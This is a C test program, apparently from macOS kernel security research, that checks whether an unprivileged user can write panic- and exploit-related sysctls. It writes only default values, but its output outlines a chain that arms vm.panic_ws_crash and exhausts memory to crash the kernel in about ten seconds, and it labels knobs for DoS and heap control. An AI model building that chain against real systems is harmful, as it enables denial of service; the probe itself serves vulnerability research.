/*
 * panic_sysctl_test.c — Test vm.panic_ws_crash writability
 *
 * SAFETY: Only writes value 0 (which is the default).
 * This confirms the sysctl IS writable from unprivileged
 * without actually enabling the panic trigger.
 *
 * Also tests other amplifier sysctls:
 *   - vfs.nspace.prevent_materialization (iCloud DoS)
 *   - security.mac.sandbox.audio_active (sandbox confusion)
 *   - debug.toggle_address_reuse (heap layout control)
 */

#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <sys/sysctl.h>

static int test_sysctl_write(const char *name, int safe_value) {
    int current = -1;
    size_t len = sizeof(current);

    /* Read current */
    int ret = sysctlbyname(name, &current, &len, NULL, 0);
    if (ret != 0) {
        printf("  [%s] READ FAILED: %s\n", name, strerror(errno));
        return -1;
    }
    printf("  [%s] current=%d", name, current);

    /* Write safe value */
    int new_val = safe_value;
    ret = sysctlbyname(name, NULL, NULL, &new_val, sizeof(new_val));
    if (ret == 0) {
        printf(" → WRITE(%d) SUCCESS", safe_value);

        /* Verify */
        int verify = -1;
        len = sizeof(verify);
        sysctlbyname(name, &verify, &len, NULL, 0);
        printf(" → verified=%d", verify);

        /* Restore original if different */
        if (current != safe_value) {
            sysctlbyname(name, NULL, NULL, &current, sizeof(current));
            printf(" → restored=%d", current);
        }
        printf(" *** WRITABLE FROM UNPRIVILEGED ***\n");
        return 1;
    } else {
        printf(" → WRITE DENIED: %s\n", strerror(errno));
        return 0;
    }
}

int main(void) {
    printf("=== Panic/Amplifier Sysctl Writability Test ===\n");
    printf("  UID: %d\n\n", getuid());

    int writable_count = 0;

    /* vm.panic_ws_crash — write 0 (safe: already the default) */
    writable_count += (test_sysctl_write("vm.panic_ws_crash", 0) > 0);

    /* vfs.nspace.prevent_materialization — write 0 (safe default) */
    writable_count += (test_sysctl_write("vfs.nspace.prevent_materialization", 0) > 0);

    /* security.mac.sandbox.audio_active — write 0 (safe default) */
    writable_count += (test_sysctl_write("security.mac.sandbox.audio_active", 0) > 0);

    /* debug.toggle_address_reuse — write 0 (safe default) */
    writable_count += (test_sysctl_write("debug.toggle_address_reuse", 0) > 0);

    /* kern.monotoniclock_offset_usecs — write 0 (safe) */
    writable_count += (test_sysctl_write("kern.monotoniclock_offset_usecs", 0) > 0);

    printf("\n  [SUMMARY] %d/5 amplifier sysctls writable from unprivileged\n", writable_count);

    if (writable_count > 0) {
        printf("\n  [ATTACK CHAIN] Combined exhaustion + vm.panic_ws_crash=1:\n");
        printf("    1. sysctl(vm.panic_ws_crash, 1)  — arm panic trigger\n");
        printf("    2. NECP 1M clients (8s)          — exhaust 2GB wired memory\n");
        printf("    3. IOSurface write-touch           — force physical pages\n");
        printf("    4. Working set pressure → PANIC    — kernel crashes on ws_crash\n");
        printf("    Total time: ~10 seconds to unprivileged kernel panic\n");
    }

    return 0;
}
